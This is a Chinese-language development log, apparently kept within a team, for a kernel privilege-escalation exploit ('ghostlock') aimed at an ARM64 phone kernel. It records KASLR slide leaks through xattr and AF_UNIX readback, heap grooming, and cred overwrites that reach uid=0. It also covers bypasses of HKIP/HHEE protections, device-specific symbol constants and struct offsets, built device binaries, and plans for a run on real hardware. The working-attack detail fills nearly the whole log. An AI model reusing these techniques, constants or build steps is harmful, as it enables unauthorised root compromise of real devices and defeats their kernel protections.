# 路线 A 进度（xattr 读回 + fake-task capture）

每行：`HH:MM 结论 日志名`

22:00 定位到 scapq panic/超时的唯一原因：**GL_HDR 偏移错位**。载荷 p[0] 落在内核页 S+GL_HDR
     （xattr 介质 GL_HDR=0x20；AF_UNIX GL_HDR=0），`gl_build_page()` 里 `GL_SCHED_CAPTURE`
     那段却直接用 `p+0x1400 / p+0x1000` 写 FT/donor，于是在 xattr 构建里 FT 的所有字段都
     错放了 +0x20：`FT->usage(+0x28)` 读成 0 ⇒ get_task_struct/put_task_struct 把 usage 打到 0
     ⇒ `__put_task_struct` → WARN(fork.c:441) → exit_creds → NULL deref（scapq-r1 的 panic），
     或者空 pi_lock/rq 路径上的 soft lockup（scapx-r1，`_raw_spin_unlock_irq` + CPU stuck）。
     证据：scapq-r1 崩溃 dump 里 FT=0xffffffdb2d101400，而 `0x100`（我们写的 usage）在
     0xffffffdb2d101448 = FT+0x48（差 0x20）；probeq-r18 的 xattr 差分把内核写回的 wait_lock
     报在载荷 +0x400，而锁的地址是 S+0x420（也差 0x20）——两条独立证据都指向 GL_HDR。
     **旁证：scap-r9（GL_HDR=0 的 AF_UNIX 构建）owner 分支走路完全成功、WRITE-LANDED、
     整条 cred 链跑完 uid=0 无 panic** —— 说明 FT 布置本身（usage=0x100、prio=0/50、
     sched_class=PRV、pair0 owner=FT、waiter prio=200）在偏移正确时是安全的，此前
     "加了 GL_SCHED_CAPTURE 就崩"不是机制问题，纯粹是偏移。

22:05 已修：glstage.c 的 capture 块改成 `p + (0x1400-GL_HDR)` / `p + (0x1000-GL_HDR)`；
     ghostlock.c 新增 `capture_xattr_diff()`（getxattr 逐字差分 + 专看载荷 +0x1530 =
     S+0x1550 = FT+0x150，并用 kallsyms 的 rt_sched_class 做 MATCH 判定）。
     注意：回退 484868d 时把原来的 xattr 读回函数一起删了（GL_CAPTURE_XATTR 只是编译宏、
     代码里没人用），scapq 之前其实**根本没读回**，所以本轮同时补上了读回。scapq-r2 进行中。

22:10 给路线 B 的备注：本仓库里唯一被证明能读回"内核写进我们页的字节"的介质是
     **shmem/xattr + getxattr**（gl-probeq-r18/r19、以及本次 capture 差分）；AF_UNIX 报文
     `recv(MSG_PEEK)` 读不回（scap-r11：peek 成功但 512 个报文内容与发送值逐字节相同）。
     另外记住载荷偏移到内核地址的换算：`kernel = S + GL_HDR + payload_off`，
     xattr 是 GL_HDR=0x20，AF_UNIX 是 0——任何"我写 p+X、内核读 S+Y"的布置都必须过这一层。

22:12 **OK: slide=0x11a4a00000**  scapq-r3  ← 路线 A 成功，捕获值与同一次启动的三个符号三方一致
     日志 work/logs/scapq-r3.log：
     - `[capture] xattr best index=127 changed=10`
     - `[capture]   +0x1530 (kernel 0x1550): 0xffffffd96d079800 -> 0xffffff91adfcdca0`
     - `[capture] FT.sched_class @payload+0x1530 = 0xffffff91adfcdca0`
     - `[capture] kallsyms rt_sched_class=0xffffff91adfcdca0  MATCH (slide capture OK)`
     - `[capture] leaked-link_rt=0x11a4a00000 (2MB aligned: 1)`
     三方交叉核对（同一次启动）：
       capture : 0xffffff91adfcdca0 - 0xffffff80095cdca0 = 0x11a4a00000
       _text   : 0xffffff91aca80000 - 0xffffff8008080000 = 0x11a4a00000
       random_table（同一 boot 的 kallsyms，与 /syms.txt 同源）:
                 0xffffff91af06e670 - 0xffffff800a66e670 = 0x11a4a00000
     三次都 = 0x11a4a00000 = 36133 × 2MB，无 panic，写原语 WRITE-LANDED，
     并且整条链跑完：`[gl] PROOF: MARK_UID0 uid=0 euid=0 pid=207`。
     结论：**路线 A 可行且端到端跑通**（不再需要路线 B 来拿 slide）。

22:16 scapq-r3 收尾：exploit 在 150s 静置后继续跑完整条 cred 链，`[gl] PROOF: MARK_UID0 uid=0 pid=207`
     早于静置已打印（QEMU 因 330s 超时被杀，exit=124，但结果在静置前已出，全程无 panic）。
     另：r3 的 `[gl] random_table=0xffffff91af06e670` 与 /syms.txt 同源（harness 就是把
     /proc/kallsyms 的 random_table 写进 /syms.txt），减链接时 0xffffff800a66e670 也得
     0x11a4a00000。
     **对设备的含义**：A 证明了"owner 分支写 &rt_sched_class → 读回 → 减链接时地址 = slide"
     这条链在 QEMU 上成立；但设备上 xattr 被 SELinux 拒、AF_UNIX MSG_PEEK 读不回
     （scap-r11），所以设备还需要一个"能读回被 walk 写过的页"的通道——路线 B（pipe 读）
     若能做到对同一页的读回，就能和 A 直接拼起来。

22:15 **设备读回介质的新线索（重要，之前"MSG_PEEK 读不回"的结论是测量错误）**：
     scap-r11 只对每个 socket **peek 队首 1 个**报文：`capture_diff()` 对 512 个 socket
     各 recv(MSG_PEEK) 一次，而 spray 是 `SPRAY_PER_SOCKET=8`、共 4096 个 order-3 报文
     （`socket_index=(spray_index/8)%SPRAY_SOCKS`），被 walk 写过的那个报文只有 1/8 概率
     在队首 → 只覆盖了 1/8 的 spray，"512 个报文内容全一致"是**抽样偏差**，不是 MSG_PEEK
     的物理限制。正确做法：**把队列 drain 干净、对每个报文逐字 diff**（recv 把 skb data
     区拷回用户态，而 skb data 区就是那块 order-3 kmalloc 页）。已在 scap 构建里实现
     `capture_unix_drain()`（GB 级显存无压力：4096×32 KiB=133 MB 拷贝）。
     如果这条成立，**路线 A 在设备上不再需要 xattr**（AF_UNIX send/recv 对 shell 域是允许的），
     slide 捕获可以直接在真机配置下完成。QEMU 验证实验排在 nosym 之后。
     另：GL_HDR=0 的 AF_UNIX 构建不受本次修复影响（`fto=0x1400-0=0x1400`、`dno=0x1000`），
     即 scap 的 FT/donor 偏移原来就是对的（scap-r9 全链 uid=0 无 panic 亦印证）；
     但 AF_UNIX 载荷 offset 0 对应内核 S+0，xattr 对应 S+0x20，两者别混用。

22:16 已按 lead 要求加 `ghostlock-scapq-nosym`：全链零符号源。
     slide 来自捕获，`random_table/init_cred/empty_zero_page/hkip_uid_root_bits/
     hkip_gid_root_bits` 全部 = `build/kout-arm64/System.map` 链接时值 + slide；
     `strings build/ghostlock-scapq-nosym | grep -c 'kallsyms\|syms.txt'` = 0/0
     （GL_NO_KALLSYMS 下 `gl_ksym()` 直接 return -1，/syms.txt 读取分支也被编译掉）。
     scapq-nosym-r1 运行中。

22:22 已加 `GUARD-DISCARD`（work/diag/GUARD-DISCARD.md 的补丁）：
     - `report_mm_cache()` 顺带记录 `g_last_mm_slabs`（本来就要读 slabs 字段，不额外 open）；
     - tight spray 之前取快照 `mm_slabs_pre_spray`（**故意不在这时开文件**：诊断用的 open 会
       把刚丢弃的 order-3 块抢走，这正是代码注释里警告的陷阱）；
     - spray 之后读 `slabs` 判定：`ok = post < pre`，打印
       `[groom] discard guard: mm slabs N -> M ok=0/1`；计数读不到（真机）时 ok=1 保持原行为；
     - walk 之前若 ok=0：打印 `[groom] ABORT-NO-DISCARD` 并 `exit(3)`，不再 panic。
     实测的成功轮（scapq-r3 / unixprobeq-r24..32）签名是 46 -> 45。

22:23 按 lead 要求加零符号断言：`GL_NO_KALLSYMS` 构建启动即打印
     `[gl] syms: disabled (GL_NO_KALLSYMS: no /proc/kallsyms, no /syms.txt, no GL_SYMS_FILE; ...)`；
     `strings exploit/build/ghostlock-scapq-nosym | grep -c 'kallsyms\|syms.txt'` = 0/0。
     注：nosym 构建里没有 "MATCH" 行可打（那是 kallsyms 交叉核对），替代物是
     `[capture] SLIDE=... 2MB_aligned=1` + `[gl] SLIDE-CHAIN ...` + 最终 PROOF。
     另 lead 已确认 BPF map 读回在真机被拒（errno 13），设备读回交给 B 的管道；A 只负责 QEMU。

22:24 旧 `/tmp` flock 无效（每次 bash 是私有 /tmp），scapq-nosym-r1 与 piperead 的 QEMU
     并发导致极慢，已中止；改用 `scripts/qemu-serial.sh`（workspace 内持久锁）重跑 r2。

22:31 **零符号链路验收通过**：`scapq-nosym-r2`（`scripts/qemu-serial.sh` 串行），全程未 panic，
     QEMU 自行 power down。日志关键字：
     - `[gl] syms: disabled (GL_NO_KALLSYMS: no /proc/kallsyms, no /syms.txt, no GL_SYMS_FILE; addresses = System.map + captured slide)`
     - `[groom] discard guard: mm slabs 45 -> 44 ok=1`（新加的写前丢弃判定生效）
     - `[capture] +0x1530 (kernel 0x1550): 0xffffffeb2dbc9800 -> 0xffffff9c9f3cdca0`
     - `[capture] SLIDE=0x1c95e00000 (leaked - 0xffffff80095cdca0) 2MB_aligned=1`
     - `[gl] SLIDE-CHAIN slide=0x1c95e00000 => random_table/init_cred/empty_zero_page/hkip_uid/hkip_gid`
     - `[gl] SYMBOL-SOURCE: none (GL_NO_KALLSYMS build; all addresses above = link-time System.map value + captured slide)`
     - `[gl] PROOF: MARK_UID0 uid=0 euid=0 pid=207` + `[proof] wrote path#0 (uid=0)` + `child status: Uid: 0 0 ... `
     六个派生地址减 `build/kout-arm64` 链接时值**全部** = 0x1c95e00000（2 MB 对齐）⇒ 捕获/派生自洽。
     断言：`strings build/ghostlock-scapq-nosym | grep -cE '^/proc/kallsyms|^/syms.txt'` = 0
     （唯一的字面出现在上面那条说明性 printf 里，不是可打开路径）。

22:33 加 `GL_HKIP_ONE_WRITE` A/B（lead 的"少写一笔"）：把两笔 hkip 位图写换成
     `*(u64*)(task+GL_TASK_PID_OFF) = (u64)tgid<<32`（低 32 位 pid=0 ⇒ hkip 第一条分支放行；
     高 32 位写 tgid 免得被当成内核线程；值非 0 以免踩 gl-cred-r31 的 rb_erase 0 值崩溃）。
     QEMU A/B 用 `GL_TASK_PID_OFF=0x6F0`（= pid 槽）；设备要用 0x5F8。
     顺手把链路偏移参数化（默认=QEMU）：`GL_OFF_REAL_CRED=0x8A0 / GL_OFF_CRED=0x8A8 /
     GL_OFF_MM_OWNER=0x318`，设备改 -D 即可（0x7A8 / 0x7B0 / 0x328）。
     `scapq-hkip1-r1` 运行中（走 qemu-serial，等 B 的锁）。
     备好的设备链接时常量（work/ota/Image-hma.kallsyms，供 nosym 设备构建用 -D 覆盖）：
       rt_sched_class=0xffffff800a35b430  random_table=0xffffff800b662220
       init_cred=0xffffff800b3d4060      empty_zero_page=0xffffff800b873000
       hkip_uid_root_bits=0xffffff800ba71000  hkip_gid_root_bits=0xffffff800ba72000

22:37 **A/B（少写一笔）结论：不可行，而且是结构性的**（scapq-hkip1-r1，捕获本身正常：
     `[capture] SLIDE=0xc71400000 ... kallsyms rt_sched_class=... MATCH ... syms agree=1`）。
     失败点：`PC is at rb_erase_cached+0xcc`，`x0 = 0x000000cf00000000`（=207<<32，我们写进去的值），
     fault `cf00000010` = 该值 +0x10。原因：**这一笔写原语存储的"值"同时被 rb_erase 当作
     `__rb_parent_color` 解引用**（parent = value & ~3），所以 value 必须是可解引用的内核指针；
     而"低 32 位=0（pid=0）+ 高 32 位=tgid"与"内核指针高字节 0xff"互斥 ⇒ 一笔同时满足
     HKIP 放行 + rb_erase 安全是不可能的。位图写法之所以能行，正是利用内核指针第 5 字节
     恒为 0xff 来置位、并让母指针落在 empty_zero_page。
     建议：保留现有 2 笔位图写（lead 也说现有设计别动）。写次数不能降到 4。

22:45 **设备构建目标 `ghostlock-dev-nosym` 已产出，-D 覆盖管道已验证（静态+运行）**：
     `make -C exploit build/ghostlock-dev-nosym` = scapq-nosym 全部 flag +
     `-DGL_NO_KALLSYMS=1` + 设备常量：
       GL_LINK_RT_SCHED_CLASS=0xffffff800a35b430  GL_LINK_RANDOM_TABLE=0xffffff800b662220
       GL_LINK_INIT_CRED=0xffffff800b3d4060      GL_LINK_EMPTY_ZERO_PAGE=0xffffff800b873000
       GL_LINK_HKIP_UID_ROOT_BITS=0xffffff800ba71000
       GL_LINK_HKIP_GID_ROOT_BITS=0xffffff800ba72000
       GL_TASK_PID_OFF=0x5f8  GL_OFF_REAL_CRED=0x7a8  GL_OFF_CRED=0x7b0  GL_OFF_MM_OWNER=0x328
     （这些宏全部是 `#ifndef` 兜底，QEMU 默认值不变，现有构建行为不变）
     sha256 = 8db93381aec342fa89751d2dbe27725c4564f2a76b4184356e69908bc3dd690f
     `strings ... | grep -cE '^/proc/kallsyms|^/syms.txt'` = **0**
     静态验证：objdump 里 movz/movk 的 16 位片段，dev 二进制只含设备常量片段
     （0xa35/0xb66/0xb3d/0xb87/0xba7），qemu 变体只含 QEMU 片段（0x95c/0xa66/0xa40/0xa80/0xaa0），
     互不出现 ⇒ -D 真的进到代码生成。
     运行验证：`scapq-explicit-r1`——把 **QEMU 链接值也用 -D 显式传入**（不靠默认值）：
       `[capture] SLIDE=0x15f8400000 2MB_aligned=1`
       `[gl] SLIDE-CHAIN slide=0x15f8400000 => random_table=0xffffff9602a6e670 init_cred=0xffffff96028030c0 empty_zero_page=0xffffff9602c04000 hkip_uid=0xffffff9602e0c000 hkip_gid=0xffffff9602e0b000`
       `[gl] PROOF: MARK_UID0 uid=0 euid=0 pid=207`，无 panic。
       四个派生地址减各自链接时值全部 = 0x15f8400000 ⇒ 无硬编码残留。
     注意（留给下一步）：device 构建的 `GL_HDR` 仍是 0x20（xattr 几何）。真机的读回介质
     换成 B 的管道后，管道载荷在内核页里的起始偏移不一定是 0x20，届时必须按 B 的实测
     重定 `-DGL_HDR=`；否则 FT/donor 布置和 `+0x1530` 读回偏移都会错位（就是 scapq-r1 那个坑）。

23:05 **AF_UNIX 全队列读回（drain-capture）开发中**，两处"假失败"陷阱已修：
     1) 调用长度：`capture_unix_drain(..., XATTR_PAYLOAD=32700)` 而 order-3 报文是
        `SPRAY_BYTES=32448` ⇒ 每条 peek 都被 `n < len` 跳过（scap-r11 那个 bug 的翻版）。
        改成 `#ifdef GL_FORCE_UNIX_SPRAY -> SPRAY_BYTES`；
     2) `GL_HDR` 不再靠默认值：xattr 组（scapq/scapq-nosym/hkip1/scapx/dev-nosym）显式
        `-DGL_HDR=0x20`，AF_UNIX 组（scap/unixcapture/dev-unix-nosym）显式 `-DGL_HDR=0`。
     读回策略按 lead 的要求改成**非破坏性**：逐 socket 逐报文 `MSG_PEEK` 头部 -> 未变则
     `recv` 掉腾出下一条；**命中（有差异）就停、不消费**，让承载 S 的 skb 继续留在队列里，
     页保持存活，后面链路的 5 笔写还能用同一页；捕获之后不再对这组 socket 做 recv/close。
     新增目标：`ghostlock-unixcapture`（QEMU 验证，保留 kallsyms 交叉核对）与
     `ghostlock-dev-unix-nosym`（设备版：AF_UNIX order-3 雨 + drain 读回 + 设备常量，
     sha256 ccd556b825bc0096d7a240598589868da79fe07838aef5757f8e294766b6b09d,
     `strings|grep -cE '^/proc/kallsyms|^/syms.txt'`=0）。
     另外：`unixcapture-r1` 被新加的 discard guard 干净拦下（`mm slabs 61 -> 61 ok=0`，
     `ABORT-NO-DISCARD`，无 panic）——这正是 guard 想要的 2/7 行为；但该轮没有走到 walk，
     所以 r2 重跑（guard 判据对 AF_UNIX 同样适用：scap-r9/r11 成功轮都是 60->59 / 61->60）。
     期望 r2 的 drain 输出：payload `+0x1550`（GL_HDR=0）由 PRV 变成 `&rt_sched_class`，
     slide 与 kallsyms `_text`/`rt_sched_class` 一致并打 `DRAIN-CAPTURE-OK`。

00:10 **AF_UNIX 队列扫描组件测试通过**（`sockscan-r2`，独立小程序，无 groom）：
     512 socketpair × 8 条 32448B 报文，把某一条的 `+0x1550` 预改成假的 `&rt_sched_class`
     再跑同样的 peek/diff/consume 逻辑：
       `[scan] RESULT peeks=25 dropped=24 short=0 hit=3 changed=1`
       `[scan] hit socket 3 sched_class=0xffffffc0deadbeef still_queued=1`
       `[scan] SCAN-COMPONENT-OK`
     即 **peek 判定 + 未命中才消费 + 命中即停** 在本 QEMU guest 上行为正确，且命中报文仍留在
     队列里（页不会被释放）——"先捕获、后链写"的顺序可行。
     在真实 exploit 里还观察到 `peeks=293`：512 对 socket 受 `RLIMIT_NOFILE` 限制实际只建了
     ~293 对（每对 2 个 fd），4096 条报文按 ~14/队塞满，说明扫描范围本身没问题；
     r3 加了诊断（scan len / 前 8 次 peek 的 n/errno / consume 失败）来定位"读不到差异"的原因。
     QEMU 上 groom 仍是抽奖：guard 口径（spray 完成时 mm slabs 必须已经减少）在 r1/r2/r4 abort、
     r3/r5/scap-drain-r1 通过后 walk 仍 panic（丢弃发生了但 32K 块没被我们的报文接住）。
     这两类失败都不会再 panic（guard）或已被证明是抽奖（page 归属）。

00:17 **OK: AF_UNIX drain-capture 成立，设备方案可简化成"一段 groom + recv 读回"**
     `work/logs/scap-drain-r3.log`（设备形态构建：AF_UNIX order-3、GL_HDR=0、GL_NO_KALLSYMS、
     无 xattr、无管道、无第二段 groom）：
       `[groom] discard guard: mm slabs 60 -> 59 ok=1`
       `[probe] ... vsize(after)=... WRITE-LANDED`
       `[capture] unix scan: peeks=355 dropped=354 hit socket=25 changed=11 (datagram left queued, page stays alive)`
       `[capture]   +0x1550 (kernel 0x1550): 0xffffffc269c11800 -> 0xffffff8237dcdca0`
       `[capture] DRAIN-CAPTURE-OK slide=0x22e800000 2MB_aligned=1`
       `[gl] SLIDE-CHAIN slide=0x22e800000 => random_table=0xffffff8238e6e670 init_cred=0xffffff8238c030c0 empty_zero_page=0xffffff8239004000 hkip_uid=0xffffff823920c000 hkip_gid=0xffffff823920b000`
       `[gl] SYMBOL-SOURCE: none`   `[gl] PROOF: MARK_UID0 uid=0 euid=0 pid=927`
     无 panic（`grep -cE 'Unable to handle|Kernel panic'` = 0）。
     交叉核对：capture 值与 5 个派生地址减各自 `build/kout-arm64` 链接时值**全部** = 0x22e800000
     （2 MB 对齐）；且后续 5 笔链写全部成功、子进程 uid 0 写出 proof ⇒ 派生地址就是运行时地址。
     副作用问题的答案：**命中报文故意留在队列里（still_queued 语义）⇒ skb/页不释放 ⇒ 链路
     5 笔写继续用同一页，PROOF 出现即证明顺序可行**；扫描只消费未命中的 354 条报文。
     组件测试 `sockscan-r2` 也独立证明 peek/消费/命中即停逻辑正确（SCAN-COMPONENT-OK）。
     设备目标：`ghostlock-dev-unix-nosym`（GL_HDR=0 + 设备常量 + GL_NO_KALLSYMS），
     sha256 = cba65be8ca3450cc0287680c16f8c2e7332cd3b3d34e50e9c1d4553d80aec0f2，
     `strings | grep -cE '^/proc/kallsyms|^/syms.txt'` = 0。
     注意：QEMU 上 groom 仍是抽奖（本序列 7 次里 4 次 guard abort、2 次 walk 读到非我们的页），
     成功的 r3 是"丢弃发生在 spray 时 + 32K 块被我们报文接住"的那一次；guard 已能干净挡掉
     第一类，第二类仍会 panic（3/7 风险，真机执行前要接受或再加 owner 校验）。

## 07:50-08:10 依据独立审查修订设备计划（真机仍零操作）

审查的 4 个致命问题全部核对成立/部分修正，逐条处置：

**致命 1（栈几何）已做静态重算，并证实"静态不可信"**：
- `work/diag/GEOMETRY-DEVICE-2026-12-14.md`。设备反汇编（raw Image，file off 0 = `_text`）：
  futex 侧 `SyS_futex 0xa0` + `do_futex 0x220`（`stp -96` + `sub #0x1c0`，fwrp 被 LTO 内联，
  waiter 以 `add x2, sp, #0xd0` 传给 `rt_mutex_wait_proxy_lock.cfi`）⇒ waiter 深度 **E−0x1f0**
  （审查者写的 do_futex=0x60 漏了 `sub #0x1c0`）；ioctl 载体侧
  `SyS_ioctl 0x60 + do_vfs_ioctl 0xb0 + erecovery_ioctl 0x10 + write_event_user 0x530`、
  buffer 在 `sp+0`、copy 1:1 ⇒ 载荷深度 **E−0x650**。
  静态 `GL_WAITER_OFF(device) = 0x460`（若用 geom.h 的 E−0x1d0 则 0x480）。
- **但同一套静态方法在 QEMU 上算 0x320，实测工作值是 0x380（差 0x60 = 一个 waiter）**
  ⇒ 静态值不能硬编码。真机必须走仓库已有的**安全运行时校准** `src/geom.c::geom_calibrate()`
  （命中走 [3'] 早退、未命中 waiter 保持内核原值，两种都不解引用攻击者数据），
  校准失败即放弃。结论：审查者"硬编码 0x380 对真机无效"成立；修法是加校准门禁而不是换一个魔数。

**致命 2（HKIP 位图不可写）已改**：删掉真机路径上的两笔位图写，新增 `GL_HKIP_PID_ZERO`
（写 `task+0x5F8` 为 0，让 `hkip_check_uid_root` 走 w8==0 放行）。由于 rb_erase 只能写
8 字节指针，做不到 4 字节清零（需 4 GiB 对齐指针且会写坏相邻 tgid 槽），所以该路径调用
`gl_bytezero()`（弱符号，缺后端返回 -1）；未链接字节写后端时打印
`HKIP-BYPASS-UNAVAILABLE` 并**拒绝换 cred**（fail-closed）。QEMU 演练目标保留位图路径
（那里 HHEE 关闭），设备目标（`ghostlock-dev` / `-dsym` / `-dev-nosym` / `-dev-unix-nosym`）
全部改为 pid0+fail-closed。字节写后端需路线 B（§3.4 管道字节写）。

**致命 3（total_vm 偏移）已修**：真机 0xC8（`task_vsize` 的 `ldr x8,[x0,#200]`；0xB8 是
hiwater_rss）。参数化 `GL_OFF_MM_TOTAL_VM`：QEMU 0xB8、设备目标 0xC8，已用生成汇编核对
（设备 `add x,x,#200`、QEMU `#184`）。"写落地"判据仍是 `/proc/<pid>/stat` 的 vsize
（=total_vm<<12），偏移改对后判据自动正确。

**致命 4（命令）已修**：`work/diag/DEVICE-RUN-PLAN-A.md` §6 改为
`./gl 0xffffffc000000000 0xffffffc080000000`、路径 `exploit/build/ghostlock-dev-unix-nosym`。

**中等问题**：计划文档已改——统计口径 5/9（非 5/7）、真机写阶段 0/4、QEMU `hhee enable=0`
不代表真机；proof 判据改为**只看控制台 `PROOF: MARK_UID0`**；新增 §5 成功清理纪律
（写回 `random_table[5].data=&sysctl_bootid` + 立即重启 + 同启动禁止二次成功，代码待实现）；
§4 补全附带写清单（hkip 位图前后 ~40 pid 位、`empty_zero_page+8`、`init_cred+8`、
write1 附带写坏 `mm->user_ns`）。计划状态改为 **BLOCKED**（G1/G2/G5 未过）。

**自查**：全部目标重新构建 0 error；设备二进制
`strings`: `hkip pid0`=1、`HKIP-BYPASS-UNAVAILABLE`=1、`hkip bit:`=0、kallsyms/syms 路径=0，
sha256 `ac15ab26b68d86d844c5c5544d56f938c22869fa1ec97fcfefd67a7c3ab9a305`；
QEMU 演练目标仍保留位图写（`hkip bit:`=3）。QEMU 冒烟（`reviewfix-r1`）进行中。

## 08:00-08:20 G2 新方案（lead 提议）与 G5 实现

**G2 新方案（direct-map 4 GiB 对齐 pid=0，一笔写）已实现**：
`GL_HKIP_PID_ZERO_DIRECTMAP`：`value = mm & ~0xffffffff`（低 32 位恒 0、direct map 内、可解引用），
写到 `task+GL_TASK_HKIP_INDEX_OFF` ⇒ `*(u32*)` 为 0 ⇒ `hkip_check_uid_root` 走 `w8==0` 放行；
代价是相邻 tgid 半字被写成指针高 32 位（垃圾 tgid，但 syscall/写文件不受影响）。
QEMU A/B 目标：`ghostlock-scapq-dmz`（QEMU 布局 pid 槽 0x6F0；A 组位图路径已知 PROOF）。
注意：`value` 必须是 **mapped** 的 4 GiB 对齐地址；若 `page_offset_base` 非 4 GiB 对齐，
`mm & ~0xffffffff` 可能落在 direct map 起点之下 → parent 解引用 fault。A/B 就是要验这一点。
`dmz-r1` 在第一次写处就吃了既有 3/7 抽奖失败（`NULL deref 0x38`，未到 HKIP），`dmz-r2` 重跑中。

**G5 已实现**（`GL_DEVICE_CLEANUP`，仅四个设备目标定义）：
换 cred 成功后，用 `locks[0]` 再写一笔把 `random_table[5].data` 恢复为
`&sysctl_bootid`（链接时 0xffffff800ba01174 + slide），打印
`[gl] CLEANUP bootid-restore rc=...`，`sleep(2)`+`sync()` 后 `reboot(RB_AUTOBOOT)`；
重启被拒则 `pause()` 永久停驻，杜绝同一启动内二次成功（第二次 put_cred 会释放静态 init_cred）。
设备二进制 sha256 = beebb6aea94f247d7e3947d7a1b5390aa16650aaed07aab2ae17588087909def
（含 `hkip pid0` + `CLEANUP bootid-restore`，无 kallsyms/syms 路径）。

## 08:25 G2 direct-map A/B：3 次尝试均未拿到判决（卡在既有抽奖）

`ghostlock-scapq-dmz`（A 组=位图路径已知 PROOF；B 组=一笔
`*(u64*)(task+0x6F0) = mm & ~0xffffffff`）：
- `dmz-r1`、`dmz-r2`、`dmz-r3` 三次都在**第一次写**处 `NULL deref 0x38` 挂掉，
  连 capture 都没到 ⇒ 没有测到 HKIP dmz 一笔写本身。
- 该失败类与改动前完全一致（`scap-drain-r1`、`unixcapture-r3`、`reviewfix-r1` 同一 `0x38`），
  属"guard 通过但 32K 块被别的分配接走"的既有抽奖；但连续 4 次（含 reviewfix）概率约 4%，
  建议独立审查前用**通过一次**的运行确认无回归，不要只看这串失败。
- 静态风险（若 A/B 后续通过也要注意）：`value = mm & ~0xffffffff` 必须落在 direct map 内；
  `page_offset_base` 是随机化的（dev 1 GiB 对齐），其 mod 4 GiB 不可读 ⇒ 4 GiB 对齐的那一个
  候选可能落在 map 外。QEMU 只有 2 GiB RAM 时甚至可能不存在 4 GiB 对齐的可映射地址
  （窗口 <4 GiB）。设备 8 GiB 下一定存在，但从 `mm` 反推具体哪一个需要知道 base 的低 32 位。
  ⇒ 若 B 组通过仅证明"这一 boot 的 base 恰好合适"，真机仍可能 fault；这是 dmz 方案与生俱来的
  不确定性，若要有后端保障还是 B 的管道字节写更稳。

## 09:00 G2 移植 + G1 阻断性发现（geom 校准实测不可达）

**G2 移植（按 progress-B.md 08:50 清单）**：
- `GL_PAIR_COUNT` 5 → **8**（空间核对：8×0x100 从 0x400 到 0xC00；FT 0x1400、载荷 32448 不冲突）。
- 从 piperead 的 `glstage.c` 原样移植 byte-granular 后端整块（`g_bz`/`bz_pg`/
  `gl_bytezero_init`/`gl_bytezero_remaining`/`gl_bytezero`），替换我之前的 weak stub；
  头文件原型同步。已编译通过，设备目标里 `gl_bytezero(idx,0)` 走 fail-closed。
- **设备风险（转告 piperead）**：`bz_pg()` 用编译期 `GL_BZ_PAGE_OFFSET=0xffffffc000000000` /
  `GL_BZ_VMEMMAP=0xffffffbf00000000`（QEMU 值）。真机 `CONFIG_RANDOMIZE_MEMORY` 会把
  page_offset_base 与 vmemmap 都随机化（notes/CURRENT-STATE §4.3 已实测 direct map 每次启动随机）
  ⇒ 设备上必须运行时求出这两个基址（或由 B 提供），否则 `PG()` 算错 → `copy_page_from_iter`
  直接 fault → panic。已参数化为 `#ifndef` 宏，供运行时覆盖。
- lead 的 pid=0 后不能用 `/proc/<pid>` 的提醒已收到：现有链路的 `/proc/<pid>/stat` 判据都在
  pid 清零**之前**；链末 `child status` 读 `/proc/<pid>/status` 需要在移入 main 时改成
  "失败则打印 (expected after pid=0)" 或改由子进程自读 `/proc/self/stat`（待与两段 groom 一起改）。

**G1 阻断性发现（实测）**：`geomtest-r1` 在 QEMU 上跑 `geom_probe_once` 全区间：
`hits=0 misses=20 aborts=1（off=0xa0 越界）`，**没有任何 HIT**。
原因（范围分析）：poll carrier 的 payload 起点 E−0x3c8、内核只把 30 个 pollfd（240B）
拷到栈上 ⇒ 最多覆盖到 E−0x2d8；而 QEMU waiter prio 在 E−0x280，需要 `off=0xf8`，
但允许上限 `off ≤ 240−0x54 = 0x9c` ⇒ **差 0x5c 够不着**。真机更糟：
poll payload E−0x3f4、waiter（静态）E−0x1a0 ⇒ 需要 `off≈0x204`，上限 0x9c。
⇒ **`geom_calibrate()` 按现设计永远校不出来**（geom.h 里"measured on both"不是这条探针测的）。
G1 需要新方案，建议二选一（需与 piperead/lead 定）：
  1) 换更浅的载体：找一个 payload 深度落在 [waiter_depth, waiter_depth+L−0x54] 的 syscall，
     设备 waiter(静态 0x1f0) ⇒ 需要 D_p∈[0x1f0,0x1f0+L−0x54] 且 L≥0x54+…；现有 poll(0x3f4)/
     mcast(0x210)/erec(0x650) 都不满足；
  2) 用 erec carrier（能到 waiter）做"行为检测"：命中时 rt_mutex_waiter_equal 在 [3'] 早退，
     CMP_REQUEUE_PI 返回值与常规 -EDEADLK 不同 → 作为 hit 判据；需先在 QEMU 上标定该返回值。
两段 groom + bytezero 的端到端 QEMU 验证因此**尚未开始**（依赖 G1 的载体选择，且需 S2 集成）。

## 09:20 G2 误判收回 + G1(ii) 安全分析（结论：自洽填充不可能）

- **G2 设备风险收回**：lead 核实 `CONFIG_RANDOMIZE_MEMORY` 为 x86 专属、设备 config 无此选项；
  且华为 `virt_to_page()` 用编译期 `PAGE_OFFSET`/`VMEMMAP_START` 的 OR 形式，KASLR 的
  memstart 随机化被吸收 ⇒ `bz_pg()` 编译期常量在真机同样正确。保留 `#ifndef` 覆盖但**不再阻塞**。
- **G1(ii) 安全分析写进 `work/diag/G1-EREC-SCAN-SAFETY.md`**：
  - 错猜时链会把 payload 假指针当真解引用：`waiter->lock` 在 [4][5] 被 `raw_spin_trylock`；
    `tree_entry` 在 [7] 被 rb_erase 读写；[9] `wake_up_process(top_waiter->task)` 把 +0x30 当
    task_struct 唤醒（读 +0x150 sched_class → 典型 panic）。
  - “任意 8 字节相位都自洽”**数学上不可能**：相位 s 要求 `w[s+0x38]=L`，相位 s+8 要求
    `w[s+0x38]=T`，而 L≠T（lock 与 task 语义不同）⇒ 矛盾；周期填充同理。
  - 替代方案（待 review 拍板）：A 先泄漏栈相位（如 task->stack）；B S1 页读回差分（命中不改 S1、
    错猜改 S1），但错猜路径的 wake/写仍不安全；C 用户批准的一次受控真机试探；D 走 B 的管道读
    先拿到内核读、直接量 waiter 地址。

## 09:40 G1 重大更正：0x60 之谜 = logger_ioctl 包装帧；但设备 erec 载体差 0x30

- 找到 `/dev/hwlog_exception` 的真实 unlocked_ioctl 包装：`hw_logger.c:logger_ioctl`
  （hw_logger.c:718 调 erecovery_ioctl）。QEMU logger_ioctl 帧 0x60；设备 logger_ioctl.cfi 帧 0x90，
  且**内联了 erecovery_ioctl**（直接 bl erecovery_write_event_user.cfi）。
- 重算：QEMU D_carrier=0x650、D_waiter=0x2d0 ⇒ **0x380 = 实测工作值** ✓（静态方法由此验证）；
